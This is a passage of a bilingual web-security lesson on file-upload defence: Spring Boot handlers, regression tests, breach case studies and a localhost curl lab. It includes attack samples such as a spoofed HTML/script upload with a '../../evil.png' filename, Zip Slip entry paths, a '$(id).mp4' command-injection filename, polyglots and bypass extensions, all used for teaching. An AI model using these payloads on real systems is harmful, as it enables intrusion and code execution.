<p><strong>Try a live local HTTP + <code>curl</code> lab on your laptop:</strong> we included a standalone HTTP server at <code>chay/sec-6-2-upload/05-lab-upload-http-cuc-bo.mjs</code> (listening strictly on <code>127.0.0.1:18565</code>). On your own machine, open two terminals and run:</p>
<pre><code class="language-bash"><span class="tok-comment"># Terminal 1: start the local hardened upload server (127.0.0.1:18565)</span>
node chay/sec-6-2-upload/05-lab-upload-http-cuc-bo.mjs

<span class="tok-comment"># Terminal 2: send a spoofed HTML file pretending to be image/png (expect HTTP 415)</span>
curl -i -X POST http://127.0.0.1:18565/api/upload/avatar &#92;
  -H "Content-Type: image/png" &#92;
  -H "X-File-Name: ../../evil.png" &#92;
  --data-binary "&lt;html&gt;&lt;script&gt;alert(1)&lt;/script&gt;&lt;/html&gt;"</code></pre>

<p><strong>Over in Spring Boot (Java):</strong> you apply the exact same five principles in Java. <em>Quick syntax note for learners new to Spring:</em> <code>@PostMapping</code> binds an HTTP <code>POST</code> route to a controller method, <code>@RequestParam("file") MultipartFile file</code> receives the uploaded multipart field, and <code>ResponseEntity&lt;?&gt;</code> lets your controller set custom HTTP status codes and security headers cleanly. First, configure multipart limits in <code>application.yml</code> (<code>spring.servlet.multipart.max-file-size: 2MB</code> and <code>max-request-size: 3MB</code>), then validate magic bytes from <code>file.getInputStream()</code>, generate a random <code>UUID</code>, and serve downloads with strict headers <em>(illustrative snippet — not executed here; mirrors Demo 3 above)</em>:</p>
<pre><code class="language-java"><span class="tok-comment">// Spring Boot 3 / Java (illustrative — not executed here; same behavior as Demo 3)</span>
@PostMapping("/api/profile/avatar")
public ResponseEntity&lt;Map&lt;String, String&gt;&gt; uploadAvatar(
    @RequestParam("file") MultipartFile file,
    Authentication auth
) throws IOException {
  if (file.isEmpty() || file.getSize() &gt; 2 * 1024 * 1024) {
    return ResponseEntity.status(HttpStatus.PAYLOAD_TOO_LARGE).build();
  }
  byte[] head = new byte[24];
  try (InputStream in = file.getInputStream()) {
    int read = in.readNBytes(head, 0, head.length);
    if (read &lt; 8 || !isPngOrJpegMagic(head)) {
      return ResponseEntity.status(HttpStatus.UNSUPPORTED_MEDIA_TYPE)
          .body(Map.of("error", "INVALID_MAGIC_BYTES"));
    }
  }
  <span class="tok-comment">// Never use file.getOriginalFilename() for storage paths!</span>
  String safeKey = "uploads/" + auth.getName() + "/" + UUID.randomUUID() + ".png";
  <span class="tok-comment">// Re-encode with ImageIO / TwelveMonkeys or store in S3/R2 via AWS SDK v2</span>
  s3StorageService.putObject(safeKey, reencodeImage(file.getInputStream()), "image/png");
  return ResponseEntity.status(HttpStatus.CREATED).body(Map.of("key", safeKey));
}

@GetMapping("/api/files/{id}")
public ResponseEntity&lt;Resource&gt; downloadFile(@PathVariable UUID id, Authentication auth) {
  StoredFile meta = fileService.findOwnedByUserOrThrow(id, auth.getName()); <span class="tok-comment">// IDOR check</span>
  ContentDisposition cd = ContentDisposition.attachment()
      .filename(sanitizeFilename(meta.displayName()), StandardCharsets.UTF_8)
      .build();
  return ResponseEntity.ok()
      .header(HttpHeaders.CONTENT_DISPOSITION, cd.toString())
      .header("X-Content-Type-Options", "nosniff")
      .header("Content-Security-Policy", "default-src 'none'; sandbox")
      .contentType(MediaType.parseMediaType(safeContentType(meta.contentType())))
      .body(s3StorageService.loadAsResource(meta.storageKey()));
}</code></pre>
<p>Notice one subtle Java bonus: if your Spring Boot app ever has to write a temporary file to local disk, ALWAYS resolve with <code>Path target = uploadRoot.resolve(safeUuidName).normalize();</code> and assert <code>if (!target.startsWith(uploadRoot)) throw new SecurityException("Path traversal");</code> (see <a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">Lesson 1.3</a> and <a href="/courses/spring-boot">Spring Boot</a>).</p>

<h3>7. Attacker's lens: real upload breaches, advanced variants, detection, and Chapter 6 map</h3>
<p>File upload bugs are not theoretical — they have repeatedly led to mass compromises on real production systems:</p>
<ul>
  <li><strong>WP File Manager plugin (2020 — <code>CVE-2020-25213</code>):</strong> A widely installed WordPress file-manager plugin shipped an elFinder connector script publicly reachable without authentication. Attackers uploaded <code>.php</code> web shells directly into the plugin's folder inside webroot and immediately executed them over HTTP for full RCE across numerous websites worldwide. <em>Defense lesson:</em> never leave unauthenticated upload endpoints exposed, and never store user uploads inside a webroot that interprets server-side scripts.</li>
  <li><strong>GitLab + ExifTool (2021 — <code>CVE-2021-22205</code> &amp; <code>CVE-2021-22204</code>):</strong> GitLab passed user-uploaded images directly to ExifTool to strip/read metadata — even on unauthenticated endpoints. A bug in ExifTool's DjVu metadata parser turned a crafted uploaded image into unauthenticated Remote Code Execution across self-hosted GitLab servers! Together with <strong>ImageTragick (2016 — <code>CVE-2016-3714</code>)</strong> from <a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">Lesson 1.3</a>, this proves a vital rule: <em>even genuine images are dangerous when processed by unpatched native/CLI tools</em>. Always keep media libraries updated and run heavy parsers (FFmpeg, ImageMagick, ExifTool) inside isolated, minimal containers with read-only filesystems and no outbound network.</li>
  <li><strong>Zip Slip (2018 — Snyk public disclosure, <code>CWE-22</code>):</strong> Uploading a <code>.zip</code> or <code>.tar</code> archive whose internal entries are named <code>../../../../etc/cron.d/pwn</code> or <code>../../WEB-INF/classes/App.class</code> caused extraction libraries across Java, Node.js, Python, and Go to overwrite arbitrary files outside the target directory. <em>Defense lesson:</em> whenever extracting archives, canonicalize every entry path and assert it begins with the extraction root directory, while capping total extracted size and file count.</li>
</ul>

<p><strong>Three advanced attack variants interviewers love to probe:</strong></p>
<ul>
  <li><strong>Upload-then-delete Race Condition:</strong> A flawed backend writes the uploaded file into <code>public/uploads/shell.php</code>, scans it 50 milliseconds later, and deletes it if invalid. An attacker simply sends continuous concurrent <code>GET /uploads/shell.php</code> requests during that 50 ms window and achieves RCE before deletion! <em>Fix:</em> never write unvalidated files into any publicly reachable folder — validate in memory or in an isolated non-public quarantine bucket first.</li>
  <li><strong>Asynchronous Malware Scanning (Quarantine &rarr; Clean Bucket — extended knowledge):</strong> For user attachments shared among teammates (PDFs, Office docs, ZIPs), magic bytes cannot tell whether a real PDF or Word file carries malware. Think of this like an <strong>airport quarantine room before luggage enters the passenger terminal</strong>: instead of freezing the user's browser while scanning a huge PDF, the app drops the file into a locked, private <strong>Quarantine bucket</strong> and leaves a ticket on a background to-do list (a job queue) for a separate helper process (a worker) running an antivirus engine like <strong>ClamAV</strong>. Only files that pass scanning are copied into the <strong>Clean bucket</strong> for others to download, while infected files stay locked away or get deleted. <em>(Note: this is extended architecture knowledge — if queues and background workers are new to you, you will learn them step-by-step in <a href="/courses/background-jobs">Queues &amp; Background Jobs</a>.)</em></li>
  <li><strong>Filename Injection into Downstream Tools:</strong> Passing an uncleaned filename like <code>$(id).mp4</code> or <code>=HYPERLINK(...)</code> into a shell command (FFmpeg) or an admin CSV export triggers Command Injection (<a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">Lesson 1.3</a>) or CSV Formula Injection. Using server-generated UUID keys eliminates this entire class at the root.</li>
</ul>

<p><strong>How security engineers hunt for file upload vulnerabilities (detection &amp; testing workflow):</strong></p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Map every upload path</span><span class="lz-d">Grep the repo for <code>multer</code>, <code>MultipartFile</code>, <code>getSignedUrl</code>, <code>PutObjectCommand</code>, and URL-import routes so no side door is missed.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Test in local lab</span><span class="lz-d">Try spoofed MIME, <code>.svg</code>/<code>.html</code>, double extension, <code>../../</code> filename, oversized stream, and swapped R2 keys on <code>/complete</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Automate SAST &amp; DAST</span><span class="lz-d">Run Semgrep rules for unsanitized <code>originalname</code> / <code>path.join</code> and inspect response headers with OWASP ZAP (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>).</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Audit storage buckets</span><span class="lz-d">Verify R2/S3 bucket policies, CORS rules, lifecycle cleanup of incomplete multipart uploads, and scan existing objects for active <code>Content-Type</code> headers.</span></div>
</div>

<p><strong>Where Lesson 6.2 sits inside Chapter 6:</strong></p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">6.1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">SSRF: when your server fetches for attackers</a></div><div class="lz-nsub">Stops your backend from fetching internal IPs and Cloud Metadata (<code>169.254.169.254</code>) — critical whenever you offer "Import file from URL".</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.2</span><div class="lz-nbody"><div class="lz-ntitle">Safe file uploads (You are here)</div><div class="lz-nsub">Validates real magic bytes, caps stream &amp; pixel sizes, isolates uploads on R2/S3 with UUID keys &amp; ownership checks, and blocks server &amp; browser execution.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Dangerous parsing: XML, YAML, deserialisation</a></div><div class="lz-nsub">Next up: what happens when your backend parses structured uploads like XML/SVG/DOCX (XXE), YAML, or untrusted JSON (prototype pollution).</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Denial of service in your own code</a></div><div class="lz-nsub">Expands size/resource defenses to ReDoS regex traps, giant JSON payloads, and CPU/RAM exhaustion.</div></div></div>
</div>

<h3>8. Lock it down with automated upload regression tests</h3>
<p>A security fix without an automated test is just a temporary wish — the very next sprint or refactor can accidentally re-enable <code>image/svg+xml</code> or drop the <code>keyBelongsToUser</code> check. Run our 8-test suite (<code>chay/sec-6-2-upload/04-test-hoi-quy-upload.mjs</code>) using Node's built-in <code>node:test</code> runner (zero packages needed):</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-6-2-upload/04-test-hoi-quy-upload.mjs (excerpt of key tests — all 8 in repo)</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import {
  SafeUploadService, MAX_AVATAR_BYTES, MAX_ATTACHMENT_BYTES,
  detectRealFileType, safePresignContentType, readStreamWithByteLimit,
  keyBelongsToUser, buildSafeDownloadHeaders, makePngBuffer,
} from './03-pipeline-upload-chuan-production.mjs';

test('1. Chan HTML gia mao tep .png bang kiem tra magic bytes', () =&gt; {
  const svc = new SafeUploadService();
  const res = svc.uploadAvatar({
    userId: 'u101',
    originalName: 'avatar.png',
    chunks: [Buffer.from('&lt;!DOCTYPE html&gt;&lt;script&gt;alert(1)&lt;/script&gt;')],
  });
  assert.equal(res.status, 415);
  assert.equal(res.code, 'UNKNOWN_FILE_SIGNATURE');
});

test('6. Chan IDOR tren /complete khi nguoi goi truyen key R2 cua nguoi khac (403 KEY_NOT_OWNED)', () =&gt; {
  const svc = new SafeUploadService();
  const presign = svc.requestPresign({
    userId: 'victim_1', originalName: 'slides.pdf', claimedContentType: 'application/pdf',
  });
  svc.simulateR2Put({
    storageKey: presign.storageKey, contentType: presign.signedContentType,
    signedContentType: presign.signedContentType, body: Buffer.from('%PDF-1.7&#92;n'),
  });
  const hijack = svc.completePresignedUpload({
    userId: 'attacker_2', storageKey: presign.storageKey, displayName: 'slides.pdf',
  });
  assert.equal(hijack.status, 403);
  assert.equal(hijack.code, 'KEY_NOT_OWNED');
  assert.equal(keyBelongsToUser('uploads/attacker_2/../victim_1/x.pdf', 'attacker_2'), false);
});</code></pre>
<p>Real output from running <code>node --test chay/sec-6-2-upload/04-test-hoi-quy-upload.mjs</code>:</p>
<div class="out">✔ 1. Chan HTML gia mao tep .png bang kiem tra magic bytes (0.640708ms)
✔ 2. Chap nhan PNG hop le, sinh key UUID va tra du header chong thuc thi (0.533708ms)
✔ 3. Chan PNG Pixel Flood (50000x50000) ngay tu header IHDR truoc khi giai nen (0.085667ms)
✔ 4. Ngat stream ngay khi tong byte thuc te vuot han muc MAX_AVATAR_BYTES (0.187125ms)
✔ 5. Ha moi noi dung chu dong (HTML, SVG, JS, XML) xuong application/octet-stream khi ky Presigned URL (0.084875ms)
✔ 6. Chan IDOR tren /complete khi nguoi goi truyen key R2 cua nguoi khac (403 KEY_NOT_OWNED) (0.222625ms)
✔ 7. Xoa ngay object qua co khoi R2 trong /complete de tranh ton dong rac vinh vien (0.106708ms)
✔ 8. Trung hoa CRLF header injection va ky tu la trong Content-Disposition (0.064917ms)
ℹ tests 8
ℹ suites 0
ℹ pass 8
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 65.314208</div>

<h3>9. How companies handle file uploads in production</h3>
<p>When a backend engineer opens a Pull Request that adds or modifies a file upload feature in a real engineering team, reviewers run through this concrete 6-point checklist:</p>
<ol>
  <li><strong>One shared upload policy module:</strong> Does every entry point (direct multipart, Presigned URL, and Import-from-URL) call the same allowlist / active-content downgrade helper?</li>
  <li><strong>Never trust client metadata:</strong> Are magic bytes verified (plus Sharp/libvips re-encoding for images), and is the storage key generated server-side as <code>prefix/{userId}/{uuid}.{safeExt}</code> with the display name stored separately in PostgreSQL?</li>
  <li><strong>Multi-layer size &amp; pixel caps:</strong> Are limits configured in Nginx, Multer/Spring multipart, Sharp <code>limitInputPixels</code>, AND verified via R2/S3 <code>HeadObject</code> + immediate deletion on violation?</li>
  <li><strong>No execution on server OR browser:</strong> Are uploads stored in R2/S3 outside webroot, served from an isolated sandbox domain (or via short-lived signed URLs for private files), with <code>nosniff</code>, <code>Content-Disposition: attachment</code>, and <code>CSP: default-src 'none'; sandbox</code>?</li>
  <li><strong>Ownership &amp; cleanup hygiene:</strong> Do <code>/complete</code>, download, delete, and background cleanup cron jobs verify <code>keyBelongsToUser</code>? Is an R2/S3 lifecycle rule configured to auto-abort stale multipart uploads and clean orphaned temp objects?</li>
  <li><strong>Isolated media/AV processing:</strong> If the feature processes videos, PDFs, or archives (FFmpeg, ImageMagick, unzip, ClamAV), does it run asynchronously in a dedicated worker container with strict CPU/RAM/time limits, read-only filesystem, and Zip Slip checks?</li>
</ol>

<p><strong>Half-fixes that look safe in code review (still vulnerable!) vs production-grade fixes:</strong></p>
<table>
  <thead>
    <tr>
      <th>Common half-fix (STILL VULNERABLE)</th>
      <th>How an attacker bypasses it</th>
      <th>Production-grade fix</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Only adding <code>&lt;input accept="image/png"&gt;</code> and JS size check in React</td>
      <td>Send raw HTTP upload via <code>curl</code> or Postman directly to the backend API</td>
      <td>Enforce every check server-side + at Nginx and R2/S3 layers</td>
    </tr>
    <tr>
      <td>Checking <code>file.mimetype.startsWith('image/')</code></td>
      <td>Send any HTML/JS with forged header <code>image/png</code>, or send <code>image/svg+xml</code> (Stored XSS)</td>
      <td>Inspect binary magic bytes against a strict allowlist (PNG/JPEG/WebP only for images)</td>
    </tr>
    <tr>
      <td>Denylisting dangerous extensions (<code>.php</code>, <code>.exe</code>, <code>.js</code>)</td>
      <td>Upload <code>.phtml</code>, <code>.svg</code>, <code>.xhtml</code>, <code>.mjs</code>, uppercase <code>.PHP</code>, or double extension <code>a.php.jpg</code></td>
      <td>Strict allowlist per feature + server-generated UUID keys (discard client extension)</td>
    </tr>
    <tr>
      <td>Checking magic bytes alone without re-encoding or safe headers</td>
      <td>Upload <code>GIF89a&lt;script&gt;...</code> polyglot or 50,000&times;50,000 PNG pixel bomb</td>
      <td>Check pixel dimensions + re-encode images with Sharp + serve with <code>nosniff</code> &amp; sandbox origin</td>
    </tr>
    <tr>
      <td>Checking <code>req.headers['content-length'] &lt;= MAX</code></td>
      <td>Send <code>Transfer-Encoding: chunked</code> (no <code>Content-Length</code> header at all) — or forge a client-declared size field/header — to bypass the check and flood RAM</td>
      <td>Count actual streamed bytes per chunk and abort immediately + Nginx <code>client_max_body_size</code></td>
    </tr>
    <tr>
      <td>Securing Multer while signing raw client <code>ContentType</code> on Presigned URLs</td>
      <td>Request presigned URL with <code>ContentType: text/html</code> or <code>image/svg+xml</code></td>
      <td>Route presign through centralized <code>safePresignContentType()</code> downgrading active types to <code>application/octet-stream</code></td>
    </tr>
    <tr>
      <td>Checking regex <code>^uploads/.*&#92;.mp4$</code> on <code>/complete</code> without owner check</td>
      <td>Submit another user's R2 key to steal or trigger cron deletion of their file</td>
      <td>Verify <code>keyBelongsToUser(key, req.user.id)</code> on <code>/complete</code>, download, delete, and cron</td>
    </tr>
    <tr>
      <td>Saving uploads in <code>public/uploads/</code> then deleting after async scan</td>
      <td>Win the race condition window before deletion, or fill VPS disk and crash DB</td>
      <td>Never write unvalidated files to webroot; use R2/S3 + Quarantine-to-Clean bucket flow</td>
    </tr>
  </tbody>
</table>

<h3>10. What interviewers will ask</h3>
<ol>
  <li><strong>"Design a secure avatar and document upload system for a Node.js + Next.js app. Walk me through every layer."</strong><br>
  <em>Short answer:</em> Split small avatars (server-proxied via Multer stream limit &rarr; magic-byte check &rarr; pixel-dimension guard &rarr; Sharp re-encode to WebP stripping EXIF &rarr; store on R2/S3 under <code>uploads/{userId}/{uuid}.webp</code>) from large documents/videos (short-lived Presigned URL with server-generated key and <code>safePresignContentType</code> downgrading HTML/SVG/JS/XML to <code>application/octet-stream</code> &rarr; client PUTs directly to R2 &rarr; <code>/complete</code> verifies <code>keyBelongsToUser</code> + <code>HeadObject</code> size and deletes oversized objects). On download, always return a <strong>server-decided allowlisted <code>Content-Type</code></strong> (downgrading unlisted/active types to <code>application/octet-stream</code>) from a <strong>separate cookieless bucket/domain</strong> (e.g., <code>cdn-user-content.example.com</code> separated from <code>app.example.com</code> so Same-Origin Policy blocks uploaded files from reading app cookies or APIs — or short-lived Presigned GET for private docs), paired with <code>X-Content-Type-Options: nosniff</code>, <code>Content-Disposition: attachment</code>, and <code>CSP: default-src 'none'; sandbox</code>.</li>
  <li><strong>"We already check magic bytes with <code>file-type</code>. Why could our upload endpoint still be vulnerable?"</strong><br>
  <em>Short answer:</em> Four reasons: (1) polyglot files carry valid magic bytes alongside embedded HTML/JS/PHP; (2) valid PNG/ZIP headers can still be pixel floods or Zip Bombs crashing RAM on decode; (3) legitimate formats like SVG, HTML, or PDF can still carry scripts/XSS if served inline on the app origin; and (4) native parsers like ExifTool (<code>CVE-2021-22204</code>) or ImageMagick (<code>CVE-2016-3714</code>) can have RCE bugs triggered by valid-looking images. You still need re-encoding, pixel caps, isolated storage/origin, safe headers, and patched sandboxed workers.</li>
  <li><strong>"What security pitfalls happen specifically with S3/R2 Presigned URL uploads?"</strong><br>
  <em>Short answer:</em> Four big ones: (1) signing the client's raw <code>Content-Type</code> allows uploading executable HTML/SVG onto the media bucket (always filter with <code>safePresignContentType()</code> — R2/S3 returns <code>403</code> if the actual PUT header differs from what was signed); (2) letting the client choose the target key or using overly long TTLs instead of signing a single server-generated key for 5–15 minutes; (3) skipping ownership checks on <code>/complete</code> allows IDOR/BOLA hijacking or deleting another user's object; and (4) assuming R2 supports S3's Presigned POST <code>content-length-range</code> policy — that policy only exists on AWS S3, while on Cloudflare R2 (and Presigned PUT in general) you must enforce size limits via <code>HeadObject</code> on <code>/complete</code> followed by immediate <code>DeleteObject</code> if oversized.</li>
  <li><strong>"What is Zip Slip and how do you prevent it in Node.js or Java?"</strong><br>
  <em>Short answer:</em> Zip Slip (CWE-22) happens when an uploaded archive contains entries like <code>../../../../etc/...</code> and the extractor joins them onto the target directory without verifying containment, overwriting arbitrary files. Fix: resolve/normalize every entry's full target path and assert it starts with the canonical extraction root + path separator before writing, while also capping total decompressed bytes and entry count to stop Zip Bombs.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li>Open <code>chay/sec-6-2-upload/03-pipeline-upload-chuan-production.mjs</code> and locate the comment <code>// TODO (Bai tap Thuc hanh)</code> inside <code>detectRealFileType(buf)</code>. Add an explicit branch that detects ZIP archive magic bytes (<code>0x50, 0x4b, 0x03, 0x04</code>) and returns <code>{ ok: false, reason: 'ARCHIVE_NOT_ALLOWED' }</code> before falling through to <code>UNKNOWN_FILE_SIGNATURE</code>.</li>
    <li>Open <code>chay/sec-6-2-upload/04-test-hoi-quy-upload.mjs</code> and add <strong>Test #9</strong> verifying that uploading a buffer starting with <code>Buffer.from([0x50, 0x4b, 0x03, 0x04, 0x14, 0x00])</code> named <code>avatar.png</code> to <code>svc.uploadAvatar(...)</code> returns <code>status: 415</code> and <code>code: 'ARCHIVE_NOT_ALLOWED'</code>.</li>
    <li>Run <code>node --test chay/sec-6-2-upload/04-test-hoi-quy-upload.mjs</code> and verify all 9 tests pass green.</li>
    <li>On your own laptop (outside a restricted sandbox), start <code>node chay/sec-6-2-upload/05-lab-upload-http-cuc-bo.mjs</code> in one terminal and run the <code>curl</code> spoofed-HTML upload command from Section 6 in a second terminal to observe HTTP <code>415 UNKNOWN_FILE_SIGNATURE</code> live over <code>127.0.0.1:18565</code>.</li>
  </ol>
  <p><strong>Done when:</strong> <code>node --test chay/sec-6-2-upload/04-test-hoi-quy-upload.mjs</code> prints <code>tests 9</code>, <code>pass 9</code>, <code>fail 0</code>, and your local <code>curl</code> against <code>127.0.0.1:18565</code> returns HTTP <code>415</code> with <code>"UNKNOWN_FILE_SIGNATURE"</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Magic bytes (File signature)</span><span class="v">The fixed header byte sequence at the start of a binary format (such as <code>89 50 4E 47</code> for PNG) used to verify a file's real type instead of its filename or HTTP header.</span></div>
  <div class="kv"><span class="k">Active content</span><span class="v">File formats a browser can execute as code or active markup (HTML, SVG, JavaScript, XML, SWF), which cause Stored XSS if served inline on your app's origin.</span></div>
  <div class="kv"><span class="k">Polyglot file</span><span class="v">A crafted file valid in two formats at once (for example, starting with <code>GIF89a</code> while embedding <code>&lt;script&gt;</code>), defeating naive magic-byte-only checks.</span></div>
  <div class="kv"><span class="k">Pixel Flood / Zip Bomb</span><span class="v">A tiny compressed image or archive that expands into gigabytes of RAM or disk when decoded/extracted, crashing the server (DoS).</span></div>
  <div class="kv"><span class="k">Presigned URL</span><span class="v">A short-lived cryptographically signed R2/S3 URL allowing clients to upload/download directly to object storage while enforcing signed headers and paths.</span></div>
  <div class="kv"><span class="k">Content-Disposition: attachment</span><span class="v">An HTTP response header forcing browsers to save a file to disk instead of rendering it inline inside the browser tab.</span></div>
  <div class="kv"><span class="k">Zip Slip (CWE-22)</span><span class="v">An archive extraction path-traversal vulnerability where entries containing <code>../../</code> escape the destination folder and overwrite arbitrary server files.</span></div>
  <div class="kv"><span class="k">Quarantine bucket</span><span class="v">An isolated non-public storage bucket where untrusted uploads land first for asynchronous antivirus/media scanning before moving to a clean bucket.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Never trust client-supplied filenames, extensions, <code>Content-Type</code> headers, or client-declared file sizes (and never assume <code>Content-Length</code> is present on chunked HTTP streams) — frontend checks are UX only.</li>
  <li>Verify real file types by reading binary magic bytes against a strict per-feature allowlist, check pixel dimensions before decoding, and re-encode user images (e.g., with Sharp) to destroy polyglots and strip EXIF metadata.</li>
  <li>Enforce size limits at every layer: Nginx reverse proxy, streaming byte counters in Multer/Spring (never buffer unlimited bytes in RAM), media decoder pixel caps, and R2/S3 verification with immediate deletion of oversized objects.</li>
  <li>Store uploads in Object Storage (Cloudflare R2 / AWS S3) under server-generated UUID keys (<code>uploads/{userId}/{uuid}.{ext}</code>) rather than local webroot, keeping display names in PostgreSQL.</li>
  <li>Route EVERY upload path (multipart, Presigned URL, Import-from-URL) through one shared policy gate that downgrades active content (HTML/SVG/JS/XML) to <code>application/octet-stream</code> and verifies <code>keyBelongsToUser</code> on <code>/complete</code> and cleanup crons.</li>
  <li>Never execute uploaded files on the server OR in the browser: isolate uploads on a separate sandbox domain and send <code>X-Content-Type-Options: nosniff</code>, sanitized <code>Content-Disposition: attachment</code>, and <code>Content-Security-Policy: default-src 'none'; sandbox</code>.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP File Upload Cheat Sheet</span><span class="lc-sub">The canonical production checklist covering allowlists, filename sanitization, size limits, storage isolation, and antivirus pipelines.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/file-upload" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — File upload vulnerabilities</span><span class="lc-sub">Interactive labs practicing MIME bypasses, polyglots, path traversal, and web shell prevention in safe sandboxes.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/434.html" target="_blank" rel="noopener">
  <span class="lc-ico">🏛️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-434 — Unrestricted Upload of File with Dangerous Type</span><span class="lc-sub">Official weakness specification, attack consequences, and architectural mitigations referenced in CVE advisories.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">Latest OWASP Top 10 taxonomy showing how insecure uploads span A06 Insecure Design, A02 Misconfiguration, A01 Broken Access Control, and A05 Injection.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Disposition" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">MDN — Content-Disposition HTTP Header</span><span class="lc-sub">Exact syntax for forcing safe file downloads (<code>attachment</code>) and avoiding filename header-injection mistakes.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Content-Type-Options" target="_blank" rel="noopener">
  <span class="lc-ico">🔒</span>
  <span class="lc-body"><span class="lc-title">MDN — X-Content-Type-Options (nosniff)</span><span class="lc-sub">How browsers enforce <code>nosniff</code> to stop MIME-sniffing attacks on uploaded assets.</span></span>
</a>
<a class="link-card" href="/courses/object-storage">
  <span class="lc-ico">☁️</span>
  <span class="lc-body"><span class="lc-title">Course: Object Storage (Cloudflare R2)</span><span class="lc-sub">Deep dive into buckets, Presigned PUT/GET URLs, CORS, lifecycle cleanup, and serving media safely on R2.</span></span>
</a>
<a class="link-card" href="/courses/media-processing">
  <span class="lc-ico">🖼️</span>
  <span class="lc-body"><span class="lc-title">Course: Media Processing (Sharp + FFmpeg)</span><span class="lc-sub">How to re-encode uploaded images with Sharp, strip EXIF metadata, and process videos safely in isolated workers.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 6 · Bài 6.2 · Tải file lên an toàn</span>
<h2>Đừng bao giờ tin cái tên ngoài vỏ — kiểm kiểu file thật, giới hạn kích thước, lưu R2/S3 và tuyệt đối không chạy file tải lên</h2>
<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>, bạn đã thấy điều gì xảy ra khi máy chủ vô tư đi tải hộ một URL do người dùng gửi lên. Bây giờ hãy nhìn sang tính năng "anh em" có mặt trong gần như mọi ứng dụng web thật: <strong>tải file lên (file upload)</strong> — ảnh đại diện (avatar), bài tập PDF sinh viên nộp, tệp đính kèm trong công việc, CV hay video ngắn. Mỗi tệp do người lạ gửi lên đều là chuỗi byte chưa đáng tin đi thẳng vào hạ tầng của bạn. Nếu backend chỉ tin phần mở rộng tên tệp (extension), tin header HTTP <code>Content-Type</code>, bỏ qua giới hạn kích thước theo luồng (streaming), lưu thẳng vào <code>public/uploads/</code> hoặc ký bừa một đường dẫn tải lên đám mây, chỉ một tệp trông vô hại cũng có thể biến thành <strong>thực thi mã từ xa (RCE — Remote Code Execution)</strong>, <strong>Stored XSS</strong> (mã độc JavaScript lưu trữ chạy trên trình duyệt nạn nhân), <strong>ghi đè tệp tuỳ ý</strong>, hoặc <strong>sập máy chủ vì cạn RAM/đầy ổ đĩa</strong>. Được định danh chính là <strong>CWE-434</strong> (<em>Unrestricted Upload of File with Dangerous Type — cho phép tải lên không giới hạn tệp mang kiểu nguy hiểm</em>), lỗi tải file không an toàn cắt ngang nhiều hạng mục của <strong>OWASP Top 10:2025</strong> — gồm <strong>A06:2025 Insecure Design</strong> (Thiết kế không an toàn, trước là A04:2021), <strong>A02:2025 Security Misconfiguration</strong> (Cấu hình bảo mật sai, trước là A05:2021), <strong>A01:2025 Broken Access Control</strong> (Phân quyền hỏng, cùng vị trí A01:2021), và <strong>A05:2025 Injection</strong> (Chèn mã, trước là A03:2021). Trong bài này, bạn sẽ tự tay phá vỡ một bộ xử lý tải file ngây thơ theo 4 cách ngay trên máy mình, soi từng byte ma thuật (magic bytes) thật và bom điểm ảnh PNG (pixel bomb), thiết kế pipeline tải file lên Cloudflare R2 / AWS S3 chuẩn production với chốt bảo vệ Presigned URL và bộ header tải về an toàn trên cả Node.js lẫn Spring Boot, rồi khoá chặt bằng 8 bài test hồi quy tự động.</p>

<div class="callout warn"><strong>Ranh giới đạo đức trước tiên:</strong> mọi tệp thử nghiệm độc hại trong bài này (HTML giả mạo, SVG chứa XSS, tên tệp đi ngược thư mục, gói quá cỡ và header bom điểm ảnh) chỉ chạy hoàn toàn trong thư mục tạm hoặc trên <code>127.0.0.1</code> ngay trên máy tính cá nhân của bạn. Tuyệt đối không đem thử khai thác tải file, web shell hay bom giải nén lên cổng thông tin trường, web của bạn học hay bất kỳ hệ thống nào khác khi chưa có sự cho phép bằng văn bản.</div>

